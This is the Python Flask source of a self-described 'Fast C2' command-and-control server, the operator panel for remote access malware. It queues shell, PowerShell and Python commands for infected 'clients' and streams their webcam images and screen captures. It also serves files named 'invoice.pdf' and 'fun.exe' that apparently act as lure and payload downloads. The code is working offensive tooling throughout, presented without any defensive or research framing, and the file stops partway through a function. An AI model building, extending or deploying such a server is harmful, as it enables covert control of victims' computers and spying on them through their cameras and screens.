# server_fast_scroll.py - Fast C2 Server with Fixed Scrolling
from flask import Flask, request, jsonify, render_template_string
import json
import os
import html
from datetime import datetime
from collections import deque, OrderedDict
import threading
from flask import send_from_directory

app = Flask(__name__)

# Data storage
client_data = OrderedDict()
command_queues = {}
command_history = {}
output_history = {}
MAX_CAPTURES = 10
MAX_COMMAND_HISTORY = 50
MAX_OUTPUT_HISTORY = 100

# Enhanced HTML template with fixed scrolling and better UX
HTML_TEMPLATE = '''
<!DOCTYPE html>
<html>
<head>
    <title>⚡ Fast C2 Control Panel</title>
    <meta charset="utf-8">
    <style>
        :root {
            --bg-dark: #0a0e14;
            --bg-panel: #1a1f2e;
            --bg-terminal: #000000;
            --text-primary: #c9d1d9;
            --text-secondary: #8b949e;
            --accent-red: #ff6b6b;
            --accent-green: #238636;
            --accent-blue: #58a6ff;
            --accent-purple: #bc8cff;
            --accent-yellow: #e3b341;
        }
        
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Segoe UI', 'Consolas', 'Monaco', monospace;
            background: var(--bg-dark);
            color: var(--text-primary);
            line-height: 1.6;
            height: 100vh;
            overflow: hidden;
        }
        
        .app-container {
            display: grid;
            grid-template-columns: 320px 1fr;
            grid-template-rows: 1fr;
            height: 100vh;
            gap: 1px;
            background: #30363d;
        }
        
        /* Sidebar */
        .sidebar {
            background: var(--bg-panel);
            display: flex;
            flex-direction: column;
            border-right: 1px solid #30363d;
            height: 100vh;
            overflow: hidden;
        }
        
        .sidebar-header {
            padding: 20px;
            border-bottom: 1px solid #30363d;
            background: linear-gradient(135deg, #1a1f2e 0%, #0d1117 100%);
            flex-shrink: 0;
        }
        
        .logo {
            display: flex;
            align-items: center;
            gap: 10px;
            margin-bottom: 15px;
        }
        
        .logo-icon {
            font-size: 24px;
            color: var(--accent-red);
        }
        
        .logo-text {
            font-size: 18px;
            font-weight: 700;
            background: linear-gradient(90deg, var(--accent-red), var(--accent-purple));
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
        }
        
        .stats-grid {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 10px;
            margin-top: 15px;
        }
        
        .stat-box {
            background: rgba(0,0,0,0.3);
            padding: 10px;
            border-radius: 6px;
            text-align: center;
        }
        
        .stat-value {
            font-size: 20px;
            font-weight: 700;
            color: var(--accent-green);
        }
        
        .stat-label {
            font-size: 11px;
            color: var(--text-secondary);
            text-transform: uppercase;
            letter-spacing: 1px;
        }
        
        .clients-section {
            flex: 1;
            overflow-y: auto;
            padding: 15px;
        }
        
        .section-title {
            font-size: 12px;
            color: var(--text-secondary);
            text-transform: uppercase;
            letter-spacing: 1px;
            margin-bottom: 15px;
            display: flex;
            align-items: center;
            gap: 8px;
        }
        
        .client-card {
            background: rgba(0,0,0,0.2);
            border: 1px solid #30363d;
            border-radius: 8px;
            padding: 15px;
            margin-bottom: 10px;
            cursor: pointer;
            transition: all 0.2s;
        }
        
        .client-card:hover {
            border-color: var(--accent-blue);
            background: rgba(88, 166, 255, 0.1);
        }
        
        .client-card.active {
            border-color: var(--accent-red);
            background: rgba(255, 107, 107, 0.1);
        }
        
        .client-header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-bottom: 8px;
        }
        
        .client-name {
            font-weight: 600;
            color: var(--accent-blue);
            font-size: 14px;
            white-space: nowrap;
            overflow: hidden;
            text-overflow: ellipsis;
        }
        
        .client-status {
            width: 8px;
            height: 8px;
            border-radius: 50%;
            background: var(--accent-green);
            animation: pulse 2s infinite;
            flex-shrink: 0;
        }
        
        .client-details {
            font-size: 11px;
            color: var(--text-secondary);
        }
        
        /* Main Content */
        .main-content {
            display: flex;
            flex-direction: column;
            background: var(--bg-dark);
            height: 100vh;
            overflow: hidden;
        }
        
        .tabs {
            display: flex;
            background: var(--bg-panel);
            border-bottom: 1px solid #30363d;
            flex-shrink: 0;
        }
        
        .tab {
            padding: 15px 25px;
            background: transparent;
            border: none;
            color: var(--text-secondary);
            cursor: pointer;
            font-family: inherit;
            font-size: 14px;
            border-bottom: 3px solid transparent;
            transition: all 0.2s;
            flex-shrink: 0;
        }
        
        .tab:hover {
            color: var(--text-primary);
            background: rgba(255,255,255,0.05);
        }
        
        .tab.active {
            color: var(--accent-blue);
            border-bottom-color: var(--accent-blue);
            background: rgba(88, 166, 255, 0.1);
        }
        
        .tab-content {
            flex: 1;
            display: none;
            overflow: hidden;
        }
        
        .tab-content.active {
            display: flex;
            flex-direction: column;
            height: calc(100vh - 53px); /* Account for tabs height */
        }
        
        /* Terminal Tab */
        .terminal-container {
            flex: 1;
            display: flex;
            flex-direction: column;
            background: var(--bg-terminal);
            border-radius: 8px;
            margin: 20px;
            overflow: hidden;
            border: 1px solid #30363d;
            box-shadow: 0 8px 32px rgba(0,0,0,0.3);
            height: calc(100% - 40px);
        }
        
        .terminal-header {
            padding: 12px 20px;
            background: rgba(0,0,0,0.5);
            border-bottom: 1px solid #30363d;
            display: flex;
            align-items: center;
            gap: 10px;
            flex-shrink: 0;
        }
        
        .terminal-dots {
            display: flex;
            gap: 6px;
        }
        
        .dot {
            width: 12px;
            height: 12px;
            border-radius: 50%;
        }
        
        .dot-red { background: #ff5f57; }
        .dot-yellow { background: #ffbd2e; }
        .dot-green { background: #28ca42; }
        
        .terminal-title {
            color: var(--text-secondary);
            font-size: 12px;
            flex: 1;
            text-align: center;
        }
        
        .terminal-body-wrapper {
            flex: 1;
            overflow: hidden;
            display: flex;
            flex-direction: column;
        }
        
        .terminal-body {
            flex: 1;
            padding: 20px;
            overflow-y: auto;
            font-family: 'Consolas', 'Monaco', monospace;
            font-size: 14px;
            line-height: 1.5;
            height: 100%;
            display: flex;
            flex-direction: column-reverse; /* This makes new content appear at bottom */
        }
        
        .terminal-output {
            display: flex;
            flex-direction: column;
            min-height: min-content;
        }
        
        .terminal-line {
            margin-bottom: 5px;
            padding: 2px 0;
            word-break: break-word;
            white-space: pre-wrap;
        }
        
        .prompt {
            color: var(--accent-green);
            font-weight: 700;
        }
        
        .command {
            color: var(--accent-blue);
        }
        
        .output {
            color: var(--text-primary);
            white-space: pre-wrap;
            word-break: break-word;
        }
        
        .error {
            color: var(--accent-red);
        }
        
        .success {
            color: var(--accent-green);
        }
        
        .info {
            color: var(--accent-yellow);
        }
        
        .terminal-input {
            padding: 15px 20px;
            background: rgba(0,0,0,0.3);
            border-top: 1px solid #30363d;
            display: flex;
            align-items: center;
            gap: 10px;
            flex-shrink: 0;
        }
        
        .input-prompt {
            color: var(--accent-green);
            font-weight: 700;
            white-space: nowrap;
        }
        
        .command-input {
            flex: 1;
            background: transparent;
            border: none;
            color: var(--text-primary);
            font-family: 'Consolas', monospace;
            font-size: 14px;
            outline: none;
        }
        
        .command-input::placeholder {
            color: var(--text-secondary);
        }
        
        .suggestions {
            display: flex;
            flex-wrap: wrap;
            gap: 8px;
            padding: 15px 20px;
            background: rgba(0,0,0,0.2);
            border-top: 1px solid #30363d;
            flex-shrink: 0;
        }
        
        .suggestion-btn {
            background: rgba(88, 166, 255, 0.1);
            border: 1px solid var(--accent-blue);
            color: var(--accent-blue);
            padding: 6px 12px;
            border-radius: 4px;
            font-size: 12px;
            cursor: pointer;
            transition: all 0.2s;
        }
        
        .suggestion-btn:hover {
            background: var(--accent-blue);
            color: white;
        }
        
        /* Visuals Tab */
        .visuals-grid {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 20px;
            padding: 20px;
            height: 100%;
            overflow: hidden;
        }
        
        .visual-box {
            background: var(--bg-panel);
            border-radius: 8px;
            padding: 20px;
            border: 1px solid #30363d;
            display: flex;
            flex-direction: column;
            height: 100%;
            overflow: hidden;
        }
        
        .visual-title {
            font-size: 14px;
            color: var(--text-secondary);
            margin-bottom: 15px;
            display: flex;
            align-items: center;
            justify-content: space-between;
            flex-shrink: 0;
        }
        
        .visual-content {
            flex: 1;
            display: flex;
            align-items: center;
            justify-content: center;
            background: black;
            border-radius: 4px;
            overflow: hidden;
            position: relative;
            min-height: 0; /* Important for flex child scrolling */
        }
        
        .visual-content img {
            max-width: 100%;
            max-height: 100%;
            object-fit: contain;
        }
        
        .timestamp-overlay {
            position: absolute;
            bottom: 10px;
            right: 10px;
            background: rgba(0,0,0,0.7);
            color: white;
            padding: 4px 8px;
            border-radius: 4px;
            font-size: 12px;
        }
        
        /* History Tab */
        .history-container {
            flex: 1;
            display: flex;
            flex-direction: column;
            overflow: hidden;
            height: 100%;
        }
        
        .history-header {
            padding: 20px;
            border-bottom: 1px solid #30363d;
            display: flex;
            justify-content: space-between;
            align-items: center;
            flex-shrink: 0;
        }
        
        .history-scroll-container {
            flex: 1;
            overflow: hidden;
            display: flex;
            flex-direction: column;
        }
        
        .history-list {
            flex: 1;
            overflow-y: auto;
            padding: 20px;
        }
        
        .history-item {
            background: var(--bg-panel);
            border-radius: 8px;
            padding: 15px;
            margin-bottom: 10px;
            border-left: 4px solid var(--accent-blue);
        }
        
        .history-item.success {
            border-left-color: var(--accent-green);
        }
        
        .history-item.error {
            border-left-color: var(--accent-red);
        }
        
        .history-item.pending {
            border-left-color: var(--accent-yellow);
            opacity: 0.7;
        }
        
        .history-header-inner {
            display: flex;
            justify-content: space-between;
            margin-bottom: 10px;
        }
        
        .history-command {
            font-family: 'Consolas', monospace;
            color: var(--text-primary);
            font-weight: 600;
            word-break: break-word;
        }
        
        .history-time {
            font-size: 12px;
            color: var(--text-secondary);
            white-space: nowrap;
            margin-left: 10px;
        }
        
        .history-output {
            font-family: 'Consolas', monospace;
            font-size: 12px;
            color: var(--text-secondary);
            white-space: pre-wrap;
            background: rgba(0,0,0,0.3);
            padding: 10px;
            border-radius: 4px;
            margin-top: 10px;
            max-height: 300px;
            overflow-y: auto;
            word-break: break-word;
        }
        
        /* Animations */
        @keyframes pulse {
            0% { opacity: 1; }
            50% { opacity: 0.5; }
            100% { opacity: 1; }
        }
        
        @keyframes blink {
            0%, 100% { opacity: 1; }
            50% { opacity: 0; }
        }
        
        .cursor {
            display: inline-block;
            width: 8px;
            height: 16px;
            background: var(--accent-green);
            animation: blink 1s infinite;
            vertical-align: middle;
            margin-left: 2px;
        }
        
        /* Scrollbar */
        ::-webkit-scrollbar {
            width: 12px;
            height: 12px;
        }
        
        ::-webkit-scrollbar-track {
            background: rgba(0,0,0,0.1);
            border-radius: 6px;
        }
        
        ::-webkit-scrollbar-thumb {
            background: #484f58;
            border-radius: 6px;
            border: 3px solid transparent;
            background-clip: padding-box;
        }
        
        ::-webkit-scrollbar-thumb:hover {
            background: #6e7681;
        }
        
        ::-webkit-scrollbar-corner {
            background: transparent;
        }
        
        /* Loading spinner */
        .loading {
            display: inline-block;
            width: 16px;
            height: 16px;
            border: 2px solid var(--text-secondary);
            border-top-color: var(--accent-blue);
            border-radius: 50%;
            animation: spin 1s linear infinite;
        }
        
        @keyframes spin {
            to { transform: rotate(360deg); }
        }
        
        /* Command status */
        .cmd-status {
            font-size: 11px;
            padding: 2px 6px;
            border-radius: 3px;
            margin-left: 8px;
        }
        
        .cmd-status-sent {
            background: rgba(88, 166, 255, 0.2);
            color: var(--accent-blue);
        }
        
        .cmd-status-executing {
            background: rgba(227, 179, 65, 0.2);
            color: var(--accent-yellow);
        }
        
        .cmd-status-success {
            background: rgba(35, 134, 54, 0.2);
            color: var(--accent-green);
        }
        
        .cmd-status-error {
            background: rgba(255, 107, 107, 0.2);
            color: var(--accent-red);
        }
    </style>
    <script>
        let selectedClient = null;
        let currentTab = 'terminal';
        let terminalHistory = [];
        let historyIndex = -1;
        let autoRefreshIntervals = {
            visuals: null,
            terminal: null,
            history: null
        };
        
        // Initialize
        document.addEventListener('DOMContentLoaded', () => {
            loadClients();
            switchTab('terminal');
            setInterval(loadClients, 2000); // Faster client refresh
            setupCommandInput();
            startAutoRefresh();
        });
        
        // Setup command input with proper Enter key handling
        function setupCommandInput() {
            const commandInput = document.getElementById('command-input');
            
            // Handle Enter key
            commandInput.addEventListener('keydown', (e) => {
                if (e.key === 'Enter') {
                    e.preventDefault(); // Prevent form submission
                    executeCommand();
                } else if (e.key === 'ArrowUp') {
                    e.preventDefault();
                    navigateHistory('up');
                } else if (e.key === 'ArrowDown') {
                    e.preventDefault();
                    navigateHistory('down');
                }
            });
            
            // Focus input
            commandInput.focus();
        }
        
        function navigateHistory(direction) {
            if (direction === 'up') {
                if (historyIndex < terminalHistory.length - 1) {
                    historyIndex++;
                    document.getElementById('command-input').value = terminalHistory[historyIndex];
                }
            } else {
                if (historyIndex > 0) {
                    historyIndex--;
                    document.getElementById('command-input').value = terminalHistory[historyIndex];
                } else if (historyIndex === 0) {
                    historyIndex = -1;
                    document.getElementById('command-input').value = '';
                }
            }
        }
        
        // Start auto-refresh based on current tab
        function startAutoRefresh() {
            // Clear existing intervals
            Object.values(autoRefreshIntervals).forEach(interval => {
                if (interval) clearInterval(interval);
            });
            
            // Set intervals based on current tab
            if (currentTab === 'visuals' && selectedClient) {
                autoRefreshIntervals.visuals = setInterval(loadVisuals, 2000);
            } else if (currentTab === 'terminal' && selectedClient) {
                autoRefreshIntervals.terminal = setInterval(loadTerminalOutput, 1000);
            } else if (currentTab === 'history' && selectedClient) {
                autoRefreshIntervals.history = setInterval(loadCommandHistory, 2000);
            }
        }
        
        // Tab switching
        function switchTab(tabName) {
            currentTab = tabName;
            
            // Update tabs
            document.querySelectorAll('.tab').forEach(tab => {
                tab.classList.remove('active');
            });
            document.querySelector(`.tab[data-tab="${tabName}"]`).classList.add('active');
            
            // Update content
            document.querySelectorAll('.tab-content').forEach(content => {
                content.classList.remove('active');
            });
            document.querySelector(`#${tabName}-tab`).classList.add('active');
            
            // Load tab-specific data
            if (tabName === 'visuals' && selectedClient) {
                loadVisuals();
            } else if (tabName === 'history' && selectedClient) {
                loadCommandHistory();
            } else if (tabName === 'terminal' && selectedClient) {
                loadTerminalOutput();
            }
            
            // Focus command input if switching to terminal
            if (tabName === 'terminal') {
                setTimeout(() => {
                    document.getElementById('command-input').focus();
                }, 100);
            }
            
            // Restart auto-refresh
            startAutoRefresh();
        }
        
        // Client management
        function loadClients() {
            fetch('/api/clients')
                .then(r => r.json())
                .then(data => {
                    updateClientsList(data.clients);
                    updateStats(data.stats);
                })
                .catch(err => console.error('Failed to load clients:', err));
        }
        
        function updateClientsList(clients) {
            const container = document.getElementById('clients-list');
            
            if (!clients || clients.length === 0) {
                container.innerHTML = '<div style="color: #8b949e; text-align: center; padding: 40px;">No clients connected</div>';
                return;
            }
            
            container.innerHTML = clients.map(client => `
                <div class="client-card ${selectedClient === client.id ? 'active' : ''}" 
                     onclick="selectClient('${escapeHtml(client.id)}')">
                    <div class="client-header">
                        <div class="client-name">${escapeHtml(client.id.split('_')[0])}</div>
                        <div class="client-status"></div>
                    </div>
                    <div class="client-details">
                        <div>${escapeHtml(client.hostname)} • ${escapeHtml(client.os)}</div>
                        <div>${escapeHtml(client.user)} • Last: ${escapeHtml(client.last_seen)}</div>
                    </div>
                </div>
            `).join('');
            
            // Auto-select first if none selected
            if (!selectedClient && clients.length > 0) {
                selectClient(clients[0].id);
            }
        }
        
        function updateStats(stats) {
            document.getElementById('total-clients').textContent = stats.total_clients;
            document.getElementById('active-commands').textContent = stats.active_commands;
            document.getElementById('total-commands').textContent = stats.total_commands;
            document.getElementById('last-update').textContent = stats.last_update;
        }
        
        function selectClient(clientId) {
            selectedClient = clientId;
            loadClients(); // Re-render to update active state
            
            // Update terminal title
            document.getElementById('terminal-client').textContent = clientId;
            
            // Load client data for current tab
            if (currentTab === 'terminal') {
                loadTerminalOutput();
            } else if (currentTab === 'visuals') {
                loadVisuals();
            } else if (currentTab === 'history') {
                loadCommandHistory();
            }
            
            // Restart auto-refresh
            startAutoRefresh();
            
            // Focus command input
            if (currentTab === 'terminal') {
                setTimeout(() => {
                    document.getElementById('command-input').focus();
                }, 100);
            }
        }
        
        // Terminal functions
        function loadTerminalOutput() {
            if (!selectedClient) return;
            
            fetch(`/api/terminal_output/${selectedClient}`)
                .then(r => r.json())
                .then(data => {
                    const container = document.getElementById('terminal-output');
                    if (data.output) {
                        container.innerHTML = data.output;
                        // Auto-scroll to bottom (newest content)
                        container.parentElement.scrollTop = 0;
                    }
                })
                .catch(err => console.error('Failed to load terminal output:', err));
        }
        
        function executeCommand() {
            if (!selectedClient) {
                addTerminalLine('error', 'No client selected! Select a client first.');
                return;
            }
            
            const input = document.getElementById('command-input');
            const command = input.value.trim();
            
            if (!command) return;
            
            // Add to history
            if (!terminalHistory.includes(command)) {
                terminalHistory.unshift(command);
                if (terminalHistory.length > 50) terminalHistory.pop();
            }
            historyIndex = -1;
            
            // Show command in terminal with "sent" status
            addTerminalLine('command', command + ' <span class="cmd-status cmd-status-sent">SENT</span>');
            
            // Send to server - FAST API
            fetch('/api/send_command_fast', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({
                    client_id: selectedClient,
                    command: command
                })
            })
            .then(r => r.json())
            .then(data => {
                if (data.success) {
                    // Update status to executing
                    updateLastCommandStatus('executing');
                    
                    // Fast poll for result
                    setTimeout(() => {
                        loadTerminalOutput();
                        setTimeout(() => loadTerminalOutput(), 500); // Double check
                    }, 300);
                } else {
                    addTerminalLine('error', `Failed to send command: ${data.error}`);
                }
            })
            .catch(error => {
                addTerminalLine('error', `Network error: ${error}`);
            });
            
            // Clear input
            input.value = '';
            input.focus();
        }
        
        function updateLastCommandStatus(status) {
            const container = document.getElementById('terminal-output');
            const lastLine = container.querySelector('.terminal-line.command:last-child');
            if (lastLine) {
                const statusMap = {
                    'sent': 'cmd-status-sent',
                    'executing': 'cmd-status-executing',
                    'success': 'cmd-status-success',
                    'error': 'cmd-status-error'
                };
                
                const statusText = status.toUpperCase();
                lastLine.innerHTML = lastLine.innerHTML.replace(
                    /<span class="cmd-status cmd-status-[^"]+">[^<]+<\/span>/,
                    `<span class="cmd-status ${statusMap[status]}">${statusText}</span>`
                );
            }
        }
        
        function addTerminalLine(type, content) {
            const container = document.getElementById('terminal-output');
            const line = document.createElement('div');
            line.className = 'terminal-line ' + type;
            
            let prefix = '';
            if (type === 'command') prefix = '<span class="prompt">$ </span><span class="command">';
            else if (type === 'error') prefix = '<span class="error">[ERROR] </span>';
            else if (type === 'success') prefix = '<span class="success">[SUCCESS] </span>';
            else if (type === 'info') prefix = '<span class="info">[INFO] </span>';
            
            let suffix = type === 'command' ? '</span>' : '';
            
            line.innerHTML = prefix + escapeHtml(content) + suffix;
            container.insertBefore(line, container.firstChild);
            return line;
        }
        
        function quickCommand(command) {
            document.getElementById('command-input').value = command;
            executeCommand();
        }
        
        // Visuals tab - with auto-refresh
        function loadVisuals() {
            if (!selectedClient) return;
            
            fetch(`/api/client_data/${selectedClient}`)
                .then(r => r.json())
                .then(data => {
                    const cameraImg = document.getElementById('camera-feed');
                    const screenImg = document.getElementById('screen-feed');
                    const cameraTime = document.getElementById('camera-time');
                    const screenTime = document.getElementById('screen-time');
                    
                    // Update camera
                    if (data.camera && data.camera !== 'no_data') {
                        cameraImg.src = `data:image/jpeg;base64,${data.camera}`;
                        cameraImg.style.display = 'block';
                        cameraImg.parentElement.querySelector('.no-data').style.display = 'none';
                        cameraTime.textContent = data.camera_time || 'Now';
                    }
                    
                    // Update screen
                    if (data.screen && data.screen !== 'no_data') {
                        screenImg.src = `data:image/png;base64,${data.screen}`;
                        screenImg.style.display = 'block';
                        screenImg.parentElement.querySelector('.no-data').style.display = 'none';
                        screenTime.textContent = data.screen_time || 'Now';
                    }
                })
                .catch(err => console.error('Failed to load visuals:', err));
        }
        
        // History tab
        function loadCommandHistory() {
            if (!selectedClient) return;
            
            fetch(`/api/command_history/${selectedClient}`)
                .then(r => r.json())
                .then(data => {
                    const container = document.getElementById('history-list');
                    if (!data.history || data.history.length === 0) {
                        container.innerHTML = '<div style="color: #8b949e; text-align: center; padding: 40px;">No command history available</div>';
                        return;
                    }
                    
                    container.innerHTML = data.history.map(item => `
                        <div class="history-item ${item.status}">
                            <div class="history-header-inner">
                                <div style="display: flex; flex-direction: column; width: 100%;">
                                    <div style="display: flex; justify-content: space-between; align-items: flex-start;">
                                        <div class="history-command">$ ${escapeHtml(item.command)}</div>
                                        <div class="history-time">${escapeHtml(item.timestamp)}</div>
                                    </div>
                                </div>
                            </div>
                            ${item.output ? `<div class="history-output">${escapeHtml(item.output)}</div>` : ''}
                        </div>
                    `).join('');
                    
                    // Auto-scroll to top (newest first)
                    container.scrollTop = 0;
                })
                .catch(err => console.error('Failed to load command history:', err));
        }
        
        // Utility
        function escapeHtml(text) {
            if (!text) return '';
            const div = document.createElement('div');
            div.textContent = text;
            return div.innerHTML;
        }
        
        // Clear all data
        function clearAllData() {
            if (confirm('⚠️ WARNING: Clear ALL data and command history?')) {
                fetch('/api/clear_all', { method: 'POST' })
                    .then(() => {
                        loadClients();
                        if (currentTab === 'terminal') loadTerminalOutput();
                        if (currentTab === 'history') loadCommandHistory();
                        if (currentTab === 'visuals') loadVisuals();
                    })
                    .catch(err => console.error('Failed to clear data:', err));
            }
        }
        
        // Manual refresh for current tab
        function manualRefresh() {
            if (currentTab === 'terminal' && selectedClient) {
                loadTerminalOutput();
            } else if (currentTab === 'visuals' && selectedClient) {
                loadVisuals();
            } else if (currentTab === 'history' && selectedClient) {
                loadCommandHistory();
            }
        }
    </script>
</head>
<body>
    <div class="app-container">
        <!-- Sidebar -->
        <div class="sidebar">
            <div class="sidebar-header">
                <div class="logo">
                    <div class="logo-icon">⚡</div>
                    <div class="logo-text">FAST C2</div>
                </div>
                <div class="stats-grid">
                    <div class="stat-box">
                        <div class="stat-value" id="total-clients">0</div>
                        <div class="stat-label">Clients</div>
                    </div>
                    <div class="stat-box">
                        <div class="stat-value" id="active-commands">0</div>
                        <div class="stat-label">Active</div>
                    </div>
                    <div class="stat-box">
                        <div class="stat-value" id="total-commands">0</div>
                        <div class="stat-label">Commands</div>
                    </div>
                    <div class="stat-box">
                        <div class="stat-value" id="last-update">--:--</div>
                        <div class="stat-label">Updated</div>
                    </div>
                </div>
            </div>
            
            <div class="clients-section">
                <div class="section-title">
                    <span>📡</span>
                    Connected Clients
                </div>
                <div id="clients-list">
                    <!-- Clients loaded dynamically -->
                </div>
            </div>
        </div>
        
        <!-- Main Content -->
        <div class="main-content">
            <!-- Tabs -->
            <div class="tabs">
                <button class="tab active" data-tab="terminal" onclick="switchTab('terminal')">
                    🖥️ Terminal
                </button>
                <button class="tab" data-tab="visuals" onclick="switchTab('visuals')">
                    📸 Visuals
                </button>
                <button class="tab" data-tab="history" onclick="switchTab('history')">
                    📜 History
                </button>
            </div>
            
            <!-- Terminal Tab -->
            <div id="terminal-tab" class="tab-content active">
                <div class="terminal-container">
                    <div class="terminal-header">
                        <div class="terminal-dots">
                            <div class="dot dot-red"></div>
                            <div class="dot dot-yellow"></div>
                            <div class="dot dot-green"></div>
                        </div>
                        <div class="terminal-title">
                            Remote Terminal: <span id="terminal-client">No client selected</span>
                        </div>
                    </div>
                    
                    <div class="terminal-body-wrapper">
                        <div class="terminal-body" id="terminal-output">
                            <div class="terminal-output">
                                <!-- Terminal lines appear here in reverse order -->
                                <div class="terminal-line info">Select a client to begin remote command execution.</div>
                                <div class="terminal-line info">Press Enter to execute commands.</div>
                                <div class="terminal-line info">Use Arrow Up/Down for command history.</div>
                            </div>
                        </div>
                    </div>
                    
                    <div class="terminal-input">
                        <div class="input-prompt">$</div>
                        <input type="text" 
                               class="command-input" 
                               id="command-input"
                               placeholder="Type command and press Enter (cmd dir, ps Get-Process, etc.)..."
                               autocomplete="off">
                        <div class="cursor"></div>
                    </div>
                    
                    <div class="suggestions">
                        <button class="suggestion-btn" onclick="quickCommand('cmd echo FAST')">echo</button>
                        <button class="suggestion-btn" onclick="quickCommand('cmd dir')">dir</button>
                        <button class="suggestion-btn" onclick="quickCommand('ps Get-Date')">Get-Date</button>
                        <button class="suggestion-btn" onclick="quickCommand('cmd ipconfig')">ipconfig</button>
                        <button class="suggestion-btn" onclick="quickCommand('cmd whoami')">whoami</button>
                        <button class="suggestion-btn" onclick="quickCommand('python import os; print(os.getcwd())')">Python</button>
                    </div>
                </div>
            </div>
            
            <!-- Visuals Tab -->
            <div id="visuals-tab" class="tab-content">
                <div class="visuals-grid">
                    <div class="visual-box">
                        <div class="visual-title">
                            <span>🎥 Camera Feed</span>
                            <span style="font-size: 12px; color: var(--text-secondary);">Auto-refresh: 2s</span>
                        </div>
                        <div class="visual-content">
                            <img id="camera-feed" style="display: none;">
                            <div class="timestamp-overlay" id="camera-time">Never</div>
                            <div class="no-data" style="color: #8b949e;">No camera data available</div>
                        </div>
                    </div>
                    
                    <div class="visual-box">
                        <div class="visual-title">
                            <span>🖥️ Screen Capture</span>
                            <span style="font-size: 12px; color: var(--text-secondary);">Auto-refresh: 2s</span>
                        </div>
                        <div class="visual-content">
                            <img id="screen-feed" style="display: none;">
                            <div class="timestamp-overlay" id="screen-time">Never</div>
                            <div class="no-data" style="color: #8b949e;">No screen data available</div>
                        </div>
                    </div>
                </div>
            </div>
            
            <!-- History Tab -->
            <div id="history-tab" class="tab-content">
                <div class="history-container">
                    <div class="history-header">
                        <div style="font-weight: 600;">Command History</div>
                        <div style="font-size: 12px; color: var(--text-secondary);">Auto-refresh: 2s</div>
                    </div>
                    <div class="history-scroll-container">
                        <div class="history-list" id="history-list">
                            <!-- Command history appears here -->
                            <div style="color: #8b949e; text-align: center; padding: 40px;">
                                No command history available
                            </div>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    </div>
</body>
</html>
'''

# API Endpoints
@app.route('/')
def index():
    """Main control panel"""
    return render_template_string(HTML_TEMPLATE)

@app.route('/invoice.pdf')
def serve_invoice():
    return send_from_directory('.', 'invoice.pdf')

@app.route('/fun.exe')
def serve_exe():
    return send_from_directory('.', 'fun.exe')

@app.route('/api/clients')
def api_clients():
    """Get list of connected clients with stats"""
    clients = []
    for client_id, data_list in client_data.items():
        if data_list:
            latest = data_list[-1]
            sys_info = latest.get('system_info', {})
            basic_info = sys_info.get('basic_info', {})
            user_info = sys_info.get('user_info', {})
            
            clients.append({
                "id": client_id,
                "hostname": basic_info.get('hostname', 'Unknown'),
                "os": f"{basic_info.get('system', 'Unknown')} {basic_info.get('release', '')}",
                "user": user_info.get('username', 'Unknown'),
                "last_seen": format_time(latest.get('timestamp'))
            })
    
    # Calculate stats
    total_commands = sum(len(h) for h in command_history.values())
    active_commands = sum(len(q) for q in command_queues.values())
    
    return jsonify({
        "clients": clients,
        "stats": {
            "total_clients": len(client_data),
            "active_commands": active_commands,
            "total_commands": total_commands,
            "last_update": datetime.now().strftime('%H:%M:%S')
        }
    })

@app.route('/api/client_data/<client_id>')
def api_client_data(client_id):
    """Get camera/screen data for client"""
    if client_id not in client_data or not client_data[client_id]:
        return jsonify({
            "camera": "no_data",
            "screen": "no_data",
            "camera_time": "Never",
            "screen_time": "Never",
            "last_seen": "Never"
        })
    
    latest = client_data[client_id][-1]
    
    return jsonify({
        "camera": latest.get('camera', 'no_data'),
        "screen": latest.get('screen', 'no_data'),
        "camera_time": format_time(latest.get('camera_timestamp')),
        "screen_time": format_time(latest.get('screen_timestamp')),
        "last_seen": format_time(latest.get('timestamp'))
    })

@app.route('/api/terminal_output/<client_id>')
def api_terminal_output(client_id):
    """Get formatted terminal output for client - FAST VERSION"""
    if client_id not in output_history:
        output_history[client_id] = deque(maxlen=MAX_OUTPUT_HISTORY)
    
    # Get last command results (limited for speed)
    output_lines = []
    recent_entries = list(output_history[client_id])[-30:]  # Only last 30 entries
    
    for entry in recent_entries:
        if entry['type'] == 'command':
            output_lines.append(f'<span class="prompt">$ </span><span class="command">{html.escape(entry["content"])}</span>')
        elif entry['type'] == 'output':
            content = html.escape(entry["content"])
            if len(content) > 2000:
                content = content[:2000] + "\n[... truncated ...]"
            output_lines.append(f'<span class="output">{content}</span>')
        elif entry['type'] == 'error':
            content = html.escape(entry["content"])
            if len(content) > 1000:
                content = content[:1000] + "..."
            output_lines.append(f'<span class="error">[ERROR] {content}</span>')
        elif entry['type'] == 'success':
            output_lines.append(f'<span class="success">[SUCCESS] {html.escape(entry["content"])}</span>')
        elif entry['type'] == 'info':
            output_lines.append(f'<span class="info">[INFO] {html.escape(entry["content"])}</span>')
    
    # Return in reverse order (newest first at bottom)
    output_lines.reverse()
    
    return jsonify({
        "output": '<div class="terminal-line">' + '</div><div class="terminal-line">'.join(output_lines) + '</div>' if output_lines else ""
    })

@app.route('/api/send_command', methods=['POST'])
def api_send_command():
    """Send command to client - ORIGINAL"""
    return api_send_command_fast(request)

@app.route('/api/send_command_fast', methods=['POST'])
def api_send_command_fast():
    """Send command to client - FAST VERSION"""
    try:
        data = request.get_json()
        client_id = data.get('client_id')
        command = data.get('command')
        
        if not client_id or not command:
            return jsonify({"success": False, "error": "Missing parameters"}), 400
        
        # Initialize queues
        if client_id not in command_queues:
            command_queues[client_id] = []
        
        # Add command to queue IMMEDIATELY
        command_queues[client_id].append({
            "cmd": command,
            "timestamp": datetime.now().isoformat()
        })
        
        # Add to output history IMMEDIATELY
        if client_id not in output_history:
            output_history[client_id] = deque(maxlen=MAX_OUTPUT_HISTORY)
        
        output_history[client_id].append({
            "type": "command",
            "content": command,
            "timestamp": datetime.now().isoformat()
        })
        
        # Add to command history
        if client_id not in command_history:
            command_history[client_id] = deque(maxlen=MAX_COMMAND_HISTORY)
        
        command_history[client_id].append({
            "timestamp": datetime.now().isoformat(),
            "command": command,
            "status": "pending",
            "output": "",
            "direction": "outgoing"
        })
        
        print(f"[FAST API] Command queued for {client_id}: {command[:80]}...")
        
        return jsonify({"success": True})
        
    except Exception as e:
        print(f"[FAST API] Send command error: {e}")
